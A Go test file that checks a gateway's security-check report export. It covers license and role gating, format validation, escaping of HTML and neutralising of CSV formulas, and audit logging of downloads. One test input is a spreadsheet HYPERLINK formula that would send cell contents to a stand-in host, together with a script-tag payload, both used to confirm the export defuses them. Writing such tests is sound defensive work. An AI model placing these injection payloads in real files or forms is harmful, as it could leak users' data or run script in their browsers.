package gateway

import (
	"net/http"
	"strings"
	"testing"
	"time"

	"github.com/mavericks-engine/mavericks/pkg/license"
)

// The report is the page as a file, for the same people, in Enterprise
// under the 2026-12 schedule; other people's text cannot run in it.
func TestSecurityReport(t *testing.T) {
	keyed := func(schedule string) *license.Manager {
		return license.Static(&license.Claims{ID: "lic-test", Edition: license.EditionEnterprise, Customer: "Acme Corp", Schedule: schedule,
			IssuedAt: time.Now().Add(-time.Hour), ExpiresAt: time.Now().Add(24 * time.Hour)})
	}
	path := "/api/admin/security-check/report?format="
	for name, lic := range map[string]*license.Manager{"no key": nil, "a key sold under 2026-10": keyed("")} {
		f := newDedicatedFixture(t, Deps{License: lic})
		id, ws, actx := f.tenant(t, "Acme")
		f.seed(t, actx, "ann", "ann@acme.test", "Ann", "tenant_admin", ws)
		if code, raw := do(t, f.srv, call{persona: "ann", tenant: id}, http.MethodGet, path+"csv", nil); code != http.StatusForbidden {
			t.Errorf("%s: %d %s, want 403", name, code, raw)
		}
	}

	f := newDedicatedFixture(t, Deps{License: keyed(license.LatestSchedule())})
	acme, ws, actx := f.tenant(t, "Acme")
	f.seed(t, actx, "ann", "ann@acme.test", "Ann", "tenant_admin", ws)
	f.seed(t, actx, "bob", "bob@acme.test", "Bob", "business_user", ws)
	ann := call{persona: "ann", tenant: acme}
	// A note somebody typed, made to run when the file is opened.
	if code, raw := do(t, f.srv, ann, http.MethodPost, "/api/admin/security-check/access_review/confirm",
		map[string]any{"note": `=HYPERLINK("http://x.test/?"&A1,"open") <script>alert(1)</script>`}); code != http.StatusOK {
		t.Fatalf("confirm: %d %s", code, raw)
	}
	if code, _ := do(t, f.srv, call{persona: "bob", tenant: acme}, http.MethodGet, path+"csv", nil); code != http.StatusForbidden {
		t.Errorf("a business user downloads the report: %d", code)
	}
	if code, _ := do(t, f.srv, ann, http.MethodGet, path+"pdf", nil); code != http.StatusBadRequest {
		t.Errorf("an unknown format: %d", code)
	}

	code, raw := do(t, f.srv, ann, http.MethodGet, path+"csv", nil)
	csv := string(raw)
	if code != http.StatusOK || !strings.Contains(csv, "Tenant Acme") || !strings.Contains(csv, "Access reviewed by a person") ||
		!strings.Contains(csv, "Confirmed by") {
		t.Fatalf("csv: %d %s", code, csv)
	}
	if strings.Contains(csv, ",=HYPERLINK") || strings.Contains(csv, `"=HYPERLINK`) {
		t.Errorf("a cell starts a formula: %s", csv)
	}

	code, raw = do(t, f.srv, ann, http.MethodGet, path+"html", nil)
	page := string(raw)
	if code != http.StatusOK || !strings.Contains(page, "<h1>Security check</h1>") || strings.Contains(page, "<script>") ||
		!strings.Contains(page, "&lt;script&gt;") {
		t.Errorf("html: %d %s", code, page)
	}

	var n int
	if err := f.reader.db.QueryRow(actx, `SELECT count(*) FROM audit.audit_event WHERE event_type = 'security_check.report'`).Scan(&n); err != nil || n != 2 {
		t.Errorf("audited downloads: %d %v", n, err)
	}
}
